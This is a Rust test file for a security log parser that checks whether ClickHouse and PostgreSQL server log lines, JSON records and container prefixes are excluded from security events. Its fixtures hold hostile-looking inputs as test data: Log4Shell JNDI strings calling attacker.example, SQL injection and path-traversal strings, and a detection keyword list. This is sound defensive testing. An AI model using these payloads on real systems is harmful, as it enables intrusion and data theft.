//! `DatabaseServerLogLine.test.ts`: a database server's own line - ClickHouse's or
//! PostgreSQL's, as ClickHouse 26.7 and PostgreSQL 15 wrote them - is never read for a
//! security record, and a line that only holds its shapes is read as before.

use std::time::Instant;

use ou_security::log_parsers::database_server::{
    is_clickhouse_server_line, is_database_server_json_record, is_database_server_log_line,
    is_postgres_server_line, skip_container_runtime_prefix,
};
use ou_security::log_parsers::{parse_security_log_line, ssh, sudo};

use super::common::{generated_texts, log_line};

fn parse(body: &str) -> usize {
    parse_security_log_line(&log_line(body)).len()
}

// What the ported text parsers read from a line, without the database server check in front.
fn read_by_each_parser(body: &str) -> usize {
    ssh::parse(&log_line(body)).len() + sudo::parse(&log_line(body)).len()
}

const CUSTOMER_LINE: &str = "2026.11.08 09:12:44.512345 [ 812 ] {7f3c2a10-5b4e-4c1a-9d2f-6419aa001122} <Error> executeQuery: Code: 241. DB::Exception: (total) memory limit exceeded: would use 3.60 GiB (attempt to allocate chunk of 4.00 MiB bytes), current RSS: 3.21 GiB, maximum: 3.60 GiB. OvercommitTracker decision: Query was selected to stop by OvercommitTracker: While executing MergeTreeSelect(pool: ReadPool, algorithm: Thread). (MEMORY_LIMIT_EXCEEDED) (version 26.7.38.18 (official build)) (from [::ffff:10.42.0.17]:44220) (query 1, line 1) (in query: SELECT _id, time, body, attributes FROM oneuptime.LogItem WHERE (projectId = '0192f1a0-0000-7000-8000-000000006419') AND (time > '2026-11-08 09:07:44') AND (multiSearchAnyCaseInsensitive(body, _CAST(['failed password', 'accepted publickey', 'invalid user ', '; command=', 'union select', '../../', '${jndi:', '%24%7bjndi', '<script'], 'Array(String)'))) ORDER BY time ASC LIMIT 1000), Stack trace (when copying this message, always include the lines below):";

const CLICKHOUSE_LINES: [(&str, &str); 6] = [
    ("plainParameters", "2026.11.09 13:04:23.240838 [ 87 ] {fe9cb701-f25d-4f87-b54d-c190941a9c60} <Error> executeQuery: Code: 158. DB::Exception: Limit for rows or bytes to read exceeded, max rows: 1.00, current rows: 200.00 thousand: While executing MergeTreeSelect(pool: ReadPool, algorithm: Thread). (TOO_MANY_ROWS) (version 26.7.13.12 (official build)) (from 127.0.0.1:42742) (query 1, line 1) (in query: SELECT count() FROM probe_logs WHERE multiSearchAnyCaseInsensitive(body, _CAST(['${jndi:', 'union select', '../../'], 'Array(String)')) AND (body != 'probe-6419-plain')), Stack trace (when copying this message, always include the lines below):"),
    ("hexParameters", "2026.11.09 13:04:23.240838 [ 87 ] {fe9cb701-f25d-4f87-b54d-c190941a9c61} <Error> executeQuery: Code: 158. DB::Exception: Limit for rows or bytes to read exceeded, max rows: 1.00, current rows: 200.00 thousand: While executing MergeTreeSelect(pool: ReadPool, algorithm: Thread). (TOO_MANY_ROWS) (version 26.7.13.12 (official build)) (from 127.0.0.1:42742) (query 1, line 1) (in query: SELECT count() FROM probe_logs WHERE multiSearchAnyCaseInsensitive(body, [unhex('247b6a6e64693a'), unhex('756e696f6e2073656c656374'), unhex('2e2e2f2e2e2f')]) AND (body != 'probe-6419-hex')), Stack trace (when copying this message, always include the lines below):"),
    ("emptyQueryId", "2026.11.09 12:25:25.350616 [ 87 ] {} <Error> TCPHandler: Code: 395. DB::Exception: Value passed to 'throwIf' function is non-zero: while executing 'FUNCTION throwIf(greater(count(), 0_UInt8) :: 1, 'union select 1 from ../../etc/passwd' :: 2) -> throwIf(greater(count(), 0_UInt8), 'union select 1 from ../../etc/passwd') UInt8 : 0'. (FUNCTION_THROW_IF_VALUE_IS_NON_ZERO), Stack trace (when copying this message, always include the lines below):"),
    ("noQueryId", "2019.05.10 10:00:00.123456 [ 45 ] <Error> executeQuery: Code: 60, e.displayText() = DB::Exception: Table default.users doesn't exist. (version 19.5.3.8 (official build)) (from 203.0.113.9:51234) (in query: SELECT * FROM users WHERE name = '' union select password from accounts --'), Stack trace:"),
    ("information", "2026.11.09 13:04:23.240838 [ 1 ] {} <Information> Application: Starting ClickHouse 26.7.13.12 (revision: 54502, git hash: 0000000000000000000000000000000000000000, build id: 0000) with ../../etc/clickhouse-server/config.xml"),
    ("wholeSecond", "2026.11.09 13:04:23 [ 87 ] {q} <Warning> executeQuery: query was slow (in query: SELECT 1 WHERE x = '${jndi:ldap://attacker.example/x}')"),
];

const POSTGRES_LINES: [(&str, &str); 12] = [
    ("statementAfterError", r#"2026-11-09 13:10:14.575 UTC [88] STATEMENT:  SELECT "Monitor"."_id" FROM "Monitor" WHERE "Monitor"."projectId" = 'not-a-uuid' AND "Monitor"."_id" IN (SELECT "monitorId" FROM "MonitorOwnerUser" WHERE "userId" = '0192f1a0-0000-7000-8000-000000006419' UNION ALL SELECT "monitorId" FROM "MonitorOwnerTeam" WHERE "teamId" IN ('0192f1a0-0000-7000-8000-000000006420'))"#),
    ("timedOutStatement", "2026-11-09 13:10:14.668 UTC [95] STATEMENT:  SET statement_timeout = '10ms'; SELECT pg_sleep(1) UNION SELECT pg_sleep(1)"),
    ("injectionThatReachedTheDatabase", r#"2026-11-09 13:10:14.575 UTC [88] ERROR:  syntax error at or near "union select password from users --" at character 42"#),
    ("slowStatementParameters", "2026-11-09 13:10:15.001 UTC [91] DETAIL:  parameters: $1 = 'Log4Shell exploit attempt: ${jndi:ldap://attacker.example/x}', $2 = '203.0.113.44'"),
    ("searchedSignInLine", "2026-11-09 13:10:16.120 UTC [97] LOG:  statement: SELECT count(*) FROM imported_logs WHERE body LIKE '%sshd[2210]: Failed password for invalid user admin from 203.0.113.7 port 52314 ssh2%'"),
    ("searchedSudoLine", "2026-11-09 13:10:16.120 UTC [97] LOG:  statement: SELECT * FROM audit WHERE line = 'Oct 19 10:00:01 web-03 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash'"),
    ("debianPrefix", r#"2026-11-09 13:10:14.575 UTC [88] app@oneuptime ERROR:  invalid input syntax for type uuid: "../../etc/passwd""#),
    ("rdsPrefix", "2026-11-09 13:10:14 UTC:10.0.0.5(51234):app@oneuptime:[88]:STATEMENT:  SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys"),
    ("cloudSqlPrefix", "2026-11-09 13:10:14.575 UTC [88]: [2-1] db=oneuptime,user=app STATEMENT:  SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys"),
    ("azurePrefix", "2026-11-09 13:10:14 UTC-6735a1b2.58-LOG:  statement: SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys"),
    ("numericZone", "2026-11-09 18:40:14.575 +0530 [88] STATEMENT:  SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys"),
    ("localZone", "2026-11-09 14:10:14.575 CET [88] STATEMENT:  SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys"),
];

const JSON_LINES: [(&str, &str); 5] = [
    (
        "clickHouse",
        r#"{"date_time_utc":"2026-11-09T13:04:23Z","date_time":"1762693463.240838","thread_name":"TCPHandler","thread_id":"87","level":"Error","query_id":"fe9cb701-f25d-4f87-b54d-c190941a9c60","logger_name":"executeQuery","message":"Code: 158. DB::Exception: Limit for rows or bytes to read exceeded. (TOO_MANY_ROWS) (version 26.7.13.12 (official build)) (from 127.0.0.1:42742) (in query: SELECT count() FROM probe_logs WHERE multiSearchAnyCaseInsensitive(body, _CAST(['${jndi:', 'union select'], 'Array(String)')))","source_file":"src/Interpreters/executeQuery.cpp; void DB::logException(ContextPtr, QueryLogElement &, bool)","source_line":"227"}"#,
    ),
    (
        "postgres",
        r#"{"timestamp":"2026-11-09 13:10:14.575 UTC","user":"postgres","dbname":"postgres","pid":88,"remote_host":"[local]","session_id":"6af1c636.58","line_num":1,"ps":"SELECT","session_start":"2026-11-09 13:10:14 UTC","vxid":"3/6","txid":0,"error_severity":"ERROR","state_code":"22P02","message":"invalid input syntax for type uuid: \"not-a-uuid\"","statement":"SELECT 1 FROM t WHERE a = '' UNION SELECT secret FROM keys","cursor_position":69,"application_name":"psql","backend_type":"client backend","query_id":0}"#,
    ),
    (
        "postgresBackground",
        r#"{"timestamp":"2026-11-09 13:09:56.385 UTC","pid":1,"session_id":"6af1c624.1","line_num":4,"session_start":"2026-11-09 13:09:56 UTC","txid":0,"error_severity":"LOG","message":"database system is ready to accept connections","backend_type":"postmaster","query_id":0}"#,
    ),
    (
        "cloudNativePg",
        r#"{"level":"info","ts":"2026-11-09T13:10:14.575Z","logger":"postgres","msg":"record","logging_pod":"oneuptime-postgres-1","record":{"log_time":"2026-11-09 13:10:14.575 UTC","user_name":"app","database_name":"oneuptime","process_id":"88","connection_from":"10.42.0.17:51234","session_id":"6af1c636.58","session_line_num":"1","command_tag":"SELECT","session_start_time":"2026-11-09 13:10:14 UTC","virtual_transaction_id":"3/6","transaction_id":"0","error_severity":"ERROR","sql_state_code":"42601","message":"syntax error at or near \"union\"","query":"SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys","query_pos":"28","application_name":"app","backend_type":"client backend","query_id":"0"}}"#,
    ),
    (
        "cloudNativePgAudit",
        r#"{"level":"info","ts":"2026-11-09T13:10:14.575Z","logger":"pgaudit","msg":"record","logging_pod":"oneuptime-postgres-1","record":{"log_time":"2026-11-09 13:10:14.575 UTC","user_name":"app","database_name":"oneuptime","process_id":"88","error_severity":"LOG","sql_state_code":"00000","backend_type":"client backend","audit":{"audit_type":"session","statement_id":"1","substatement_id":"1","class":"READ","command":"SELECT","statement":"SELECT * FROM t WHERE a = '' UNION SELECT secret FROM keys","parameter":"<not logged>"}}}"#,
    ),
];

const NOT_DATABASE_LINES: [(&str, &str); 15] = [
    ("urlSpellsClickHouseLine", r#"203.0.113.44 - - [09/Nov/2026:13:04:23 +0000] "GET /?q=2026.11.09%2013:04:23.240838%20[%2087%20]%20{}%20<Error>%20${jndi:ldap://attacker.example/x} HTTP/1.1" 404 0 "-" "curl/8.5.0""#),
    ("headerMidLine", "WARN rejected header X-Api-Version=2026.11.09 13:04:23.240838 [ 87 ] {} <Error> ${jndi:ldap://attacker.example/x} from 203.0.113.44 on /api/v1/orders"),
    ("jsonWithItsOwnFields", r#"{"level":"warn","thread_id":"1","query_id":"2","logger_name":"http","source_file":"server.js","message":"rejected header ${jndi:ldap://attacker.example/x}","client_ip":"203.0.113.44","path":"/api/v1/orders"}"#),
    ("jsonCloudNativePgLookalike", r#"{"level":"info","ts":"2026-11-09T13:10:14.575Z","logger":"postgres","msg":"record","record":{"error_severity":"LOG"},"client_ip":"203.0.113.44","header":"${jndi:ldap://attacker.example/x}"}"#),
    ("pythonAsctime", "2026-11-09 13:10:14,575 ERROR:  rejected header X-Api-Version=${jndi:ldap://attacker.example/x} from 203.0.113.44"),
    ("levelAfterTime", "2026-11-09 13:10:14.575 INFO ERROR:  rejected header X-Api-Version=${jndi:ldap://attacker.example/x} from 203.0.113.44"),
    ("clientSeverityAfterQuote", r#"2026-11-09 13:10:14 UTC INFO request client_ip=203.0.113.44 user_agent="x ERROR:  ${jndi:ldap://attacker.example/x}""#),
    ("clientSeverityAfterQueryString", "2026-11-09 13:10:14 UTC INFO GET /search?q=x ERROR:  ${jndi:ldap://attacker.example/x} from 203.0.113.44"),
    ("logback", "2026-11-09 13:10:14.575 [http-nio-8080-exec-1] WARN  c.e.Api - rejected header X-Api-Version=${jndi:ldap://attacker.example/x} from 203.0.113.44"),
    ("syslogHostName", "2026-11-09 13:10:14 PROD sshd[2210]: Failed password for invalid user admin from 203.0.113.7 port 52314 ssh2"),
    ("springBoot", "2026-11-09T13:10:14.575Z  WARN 1 --- [nio-8080-exec-1] c.e.Api : rejected header X-Api-Version=${jndi:ldap://attacker.example/x} from 203.0.113.44"),
    ("containerAccessLog", r#"2026-11-09T13:04:23.240838123Z stdout F 203.0.113.44 - - [09/Nov/2026:13:04:23 +0000] "GET /?x=${jndi:ldap://attacker.example/x} HTTP/1.1" 404 0 "-" "curl/8.5.0""#),
    ("headerOnALaterLine", "203.0.113.44 - - [09/Nov/2026:13:04:23 +0000] \"GET /?x=${jndi:ldap://attacker.example/x} HTTP/1.1\" 404 0 \"-\" \"curl/8.5.0\"\n2026.11.09 13:04:23.240838 [ 87 ] {} <Error> executeQuery: x"),
    ("unknownLevel", "2026.11.09 13:04:23.240838 [ 87 ] {} <Access> 203.0.113.44 GET /?x=${jndi:ldap://attacker.example/x}"),
    ("unclosedThread", "2026.11.09 13:04:23.240838 [ 87 {} <Error> 203.0.113.44 GET /?x=${jndi:ldap://attacker.example/x}"),
];

fn line_named<'a>(lines: &[(&str, &'a str)], name: &str) -> &'a str {
    lines
        .iter()
        .find(|(candidate, _)| *candidate == name)
        .map(|(_, line)| *line)
        .unwrap_or("")
}

#[test]
fn the_line_of_issue_6419_is_clickhouses_own_and_no_parser_makes_an_event_of_it() {
    assert!(is_database_server_log_line(CUSTOMER_LINE));
    assert_eq!(parse(CUSTOMER_LINE), 0);
}

#[test]
fn clickhouses_lines_are_never_read_for_a_security_record() {
    for (name, line) in CLICKHOUSE_LINES {
        assert!(is_clickhouse_server_line(line, 0), "{name}");
        assert!(is_database_server_log_line(line), "{name}");
        assert_eq!(parse(line), 0, "{name}");
    }
}

#[test]
fn postgresqls_lines_are_never_read_for_a_security_record() {
    for (name, line) in POSTGRES_LINES {
        assert!(is_postgres_server_line(line, 0), "{name}");
        assert!(is_database_server_log_line(line), "{name}");
        assert_eq!(parse(line), 0, "{name}");
    }
}

#[test]
fn postgresqls_lines_would_otherwise_read_as_sign_ins_and_sudo() {
    for name in ["searchedSignInLine", "searchedSudoLine"] {
        assert_eq!(
            read_by_each_parser(line_named(&POSTGRES_LINES, name)),
            1,
            "{name}"
        );
    }
}

#[test]
fn postgresqls_own_lines_with_no_query_in_them_are_its_own_too() {
    for line in [
        "2026-11-09 13:09:56.385 UTC [1] LOG:  starting PostgreSQL 15.19 (Debian 15.19-1.pgdg130+1) on x86_64-pc-linux-gnu, compiled by gcc (Debian 14.2.0-19) 14.2.0, 64-bit",
        "2026-11-09 13:10:14.668 UTC [95] ERROR:  canceling statement due to statement timeout",
        r#"2026-11-09 13:10:14.575 UTC [88] ERROR:  invalid input syntax for type uuid: "not-a-uuid" at character 69"#,
        "2026-11-09 13:10:14.575 UTC [88] HINT:  No operator matches the given name and argument types.",
        "2026-11-09 13:10:14.575 UTC [88] CONTEXT:  PL/pgSQL function f() line 3 at RAISE",
        r#"2026-11-09 13:10:14.575 UTC [88] FATAL:  password authentication failed for user "app""#,
        r#"2026-11-09 13:10:14.575 UTC [88] DEBUG2:  autovacuum: processing database "oneuptime""#,
    ] {
        assert!(is_database_server_log_line(line), "{line}");
    }
}

#[test]
fn a_database_servers_json_record_is_never_read_for_a_security_record() {
    for (name, line) in JSON_LINES {
        assert!(is_database_server_json_record(line), "{name}");
        assert!(is_database_server_log_line(line), "{name}");
        assert_eq!(parse(line), 0, "{name}");
    }
}

#[test]
fn a_container_runtimes_prefix_is_read_past() {
    let prefix = "2026-11-09T13:04:23.240838123Z stderr F ";

    assert_eq!(
        skip_container_runtime_prefix(&format!("{prefix}{CUSTOMER_LINE}")),
        prefix.len()
    );
    assert_eq!(skip_container_runtime_prefix(CUSTOMER_LINE), 0);

    for line in [
        CUSTOMER_LINE,
        line_named(&POSTGRES_LINES, "timedOutStatement"),
        line_named(&JSON_LINES, "cloudNativePg"),
    ] {
        assert!(is_database_server_log_line(&format!("{prefix}{line}")));
        assert!(is_database_server_log_line(&format!(
            "2026-11-09T13:04:23Z stdout P {line}"
        )));
        assert_eq!(parse(&format!("{prefix}{line}")), 0);
    }

    // Not a runtime's prefix: no stream, an unknown tag.
    assert_eq!(
        skip_container_runtime_prefix(&format!("2026-11-09T13:04:23Z journal F {CUSTOMER_LINE}")),
        0
    );
    assert_eq!(
        skip_container_runtime_prefix(&format!("2026-11-09T13:04:23Z stderr X {CUSTOMER_LINE}")),
        0
    );
}

#[test]
fn leading_white_space_is_read_past_and_an_empty_line_is_nobodys() {
    assert!(is_database_server_log_line(&format!("  \t{CUSTOMER_LINE}")));
    assert!(!is_database_server_log_line(""));
    assert!(!is_database_server_log_line("   "));
}

#[test]
fn a_line_that_only_holds_a_database_servers_shapes_is_read_as_before() {
    for (name, line) in NOT_DATABASE_LINES {
        assert!(!is_database_server_log_line(line), "{name}");
    }
}

#[test]
fn those_lines_are_still_the_sign_ins_they_hold_from_the_clients_address() {
    let events =
        parse_security_log_line(&log_line(line_named(&NOT_DATABASE_LINES, "syslogHostName")));

    assert_eq!(events.len(), 1);
    assert_eq!(events[0].principal_ip, "203.0.113.7");
}

#[test]
fn clickhouses_header_is_read_exactly() {
    let tail = " executeQuery: x";
    let long_query_id = format!(
        "2026.11.09 13:04:23.240838 [ 87 ] {{{}}} <Error>",
        "q".repeat(300)
    );

    for header in [
        "2026.11.09 13:04:23.240838 [ 87 ] {} <Error>x",
        "2026.11.09 13:04:23.240838 [ 87 ] {} Error>",
        "2026.11.09 13:04:23.240838 [ 87 ] {} <error>",
        "2026.11.09 13:04:23.240838 [ ] {} <Error>",
        "2026.11.09 13:04:23.240838 [ x ] {} <Error>",
        "2026.11.09 13:04:23.240838 [ 87 ]{} <Error>",
        "2026.11.09 13:04:23.240838 [ 87 ] {} <Error",
        "2026.11.09 13:04:23. [ 87 ] {} <Error>",
        "2026.11.09 13:04 [ 87 ] {} <Error>",
        "2026-11-09 13:04:23.240838 [ 87 ] {} <Error>",
        "2026.11.9 13:04:23.240838 [ 87 ] {} <Error>",
        "2026.11.09T13:04:23.240838 [ 87 ] {} <Error>",
        long_query_id.as_str(),
        "2026.11.09 13:04:23.240838 [ 87 ] {unclosed <Error>",
    ] {
        assert!(
            !is_clickhouse_server_line(&format!("{header}{tail}"), 0),
            "{header}"
        );
    }

    for level in [
        "Fatal",
        "Critical",
        "Error",
        "Warning",
        "Notice",
        "Information",
        "Debug",
        "Trace",
        "Test",
    ] {
        assert!(is_clickhouse_server_line(
            &format!("2026.11.09 13:04:23.240838 [ 87 ] {{}} <{level}>{tail}"),
            0
        ));
    }

    assert!(is_clickhouse_server_line(
        "2026.11.09 13:04:23.240838123 [  87  ] {a:b c} <Debug> x",
        0
    ));
}

#[test]
fn postgresqls_prefix_ends_at_its_severity_and_only_at_one() {
    for severity in [
        "DEBUG",
        "DEBUG1",
        "DEBUG5",
        "LOG",
        "INFO",
        "NOTICE",
        "WARNING",
        "ERROR",
        "FATAL",
        "PANIC",
        "DETAIL",
        "HINT",
        "QUERY",
        "CONTEXT",
        "LOCATION",
        "STATEMENT",
    ] {
        assert!(is_postgres_server_line(
            &format!("2026-11-09 13:10:14.575 UTC [88] {severity}:  x"),
            0
        ));
    }

    let far = format!(
        "2026-11-09 13:10:14.575 UTC {}ERROR:  x",
        "[88] ".repeat(40)
    );

    for line in [
        "2026-11-09 13:10:14.575 UTC [88] ERROR: x",
        "2026-11-09 13:10:14.575 UTC [88] MYERROR:  x",
        "2026-11-09 13:10:14.575 UTC [88] error:  x",
        far.as_str(),
        "2026-11-09 13:10 UTC [88] ERROR:  x",
        "2026/11/09 13:10:14 UTC [88] ERROR:  x",
        "2026-11-09 13:10:14.575UTC [88] ERROR:  x",
        "2026-11-09 13:10:14. UTC [88] ERROR:  x",
        "2026-11-09 13:10:14.575 UTCX [88] ERROR:  x",
        "2026-11-09 13:10:14.575 UTC1 [88] ERROR:  x",
        "2026-11-09 13:10:14.575 utc [88] ERROR:  x",
        "2026-11-09 13:10:14.575 + [88] ERROR:  x",
        "2026-11-09 13:10:14.575 +05x [88] ERROR:  x",
        r#"2026-11-09 13:10:14.575 UTC [88] "ERROR:  x"#,
        "2026-11-09 13:10:14.575 UTC [88] {ERROR:  x",
        "2026-11-09 13:10:14.575 UTC [88] $ERROR:  x",
        "2026-11-09 13:10:14.575 UTC [88] a=1&ERROR:  x",
        "2026-11-09 13:10:14.575 UTC [88] 'ERROR:  x",
        "2026-11-09 13:10:14.575 UTC [88] 100% ERROR:  x",
    ] {
        assert!(!is_postgres_server_line(line, 0), "{line}");
    }

    // What follows the severity is the server's message, whatever it holds.
    assert!(is_postgres_server_line(
        r#"2026-11-09 13:10:14.575 UTC [88] ERROR:  "x" ${jndi:ldap://a/b} ?&;%"#,
        0
    ));
}

#[test]
fn whatever_a_servers_message_holds_its_line_is_its_own() {
    let alphabet = [
        "${jndi:ldap://attacker.example/x}",
        "' union select password from users --",
        "../../etc/passwd",
        "Failed password for invalid user admin from 203.0.113.7 port 22 ssh2",
        " ; COMMAND=/bin/bash",
        "CEF:0|Vendor|Product|1|100|Blocked|10|src=203.0.113.9",
        "\"",
        "{",
        "}",
        " ",
        ":  ",
        "ERROR:  ",
        "\n",
        "x",
        "203.0.113.44",
    ];
    let headers = [
        "2026.11.09 13:04:23.240838 [ 87 ] {fe9cb701} <Error> executeQuery: ",
        "2026.11.09 13:04:23.240838 [ 87 ] {} <Information> Application: ",
        "2026-11-09 13:10:14.575 UTC [88] STATEMENT:  ",
        "2026-11-09 13:10:14 UTC:10.0.0.5(51234):app@oneuptime:[88]:LOG:  ",
        "2026-11-09T13:04:23.240838123Z stderr F 2026-11-09 13:10:14.575 UTC [88] ERROR:  ",
    ];

    for message in generated_texts(600, 6419, &alphabet, 8) {
        for header in headers {
            let line = format!("{header}{message}");

            assert!(is_database_server_log_line(&line), "{line:?}");
            assert_eq!(parse(&line), 0, "{line:?}");
        }
    }
}

#[test]
fn a_servers_header_anywhere_but_at_the_start_of_a_line_makes_nothing_of_it() {
    let alphabet = [
        "203.0.113.44 ",
        "GET /?q=",
        "WARN ",
        "x",
        " ",
        "\"",
        "[",
        "2026.11.09 13:04:23.240838 [ 87 ] {} <Error> ",
        "2026-11-09 13:10:14.575 UTC [88] ERROR:  ",
        "\n",
    ];

    for start in ["a", "WARN ", "203.0.113.44 ", "[", "\"", "-"] {
        for text in generated_texts(300, 6420, &alphabet, 8) {
            let line = format!("{start}{text}");

            assert!(!is_database_server_log_line(&line), "{line:?}");
        }
    }
}

#[test]
fn four_hundred_thousand_characters_of_the_shapes_it_reads_take_time_in_line_with_them() {
    let length = 400_000;
    let lines = [
        format!("2026.11.09 13:04:23.240838 [ 87 ] {{{}", "q".repeat(length)),
        format!(
            "2026.11.09 13:04:23.240838 [{}87{}",
            " ".repeat(length),
            " ".repeat(length)
        ),
        format!("2026.11.09 13:04:23.{}", "1".repeat(length)),
        format!("2026-11-09 13:10:14.575 UTC {}", ":  ".repeat(length / 3)),
        format!("2026-11-09 13:10:14.575 UTC {}:  x", "E".repeat(length)),
        format!(
            "2026-11-09 13:10:14.575 UTC [88] ERROR:  {}",
            "x".repeat(length)
        ),
        format!(
            "{{\"logger_name\":\"x\",\"error_severity\":\"x\",\"q\":\"{}\"}}",
            "x".repeat(length)
        ),
        format!(
            "{{\"logger_name\":\"x\",{}\"b\":1}}",
            "\"a\":1,".repeat(length / 6)
        ),
        format!("2026-11-09T{}", "1".repeat(length)),
    ];

    let started = Instant::now();
    let read = lines
        .iter()
        .filter(|line| is_database_server_log_line(line))
        .count();

    assert!(started.elapsed().as_millis() < 2000);
    assert_eq!(read, 1);
}
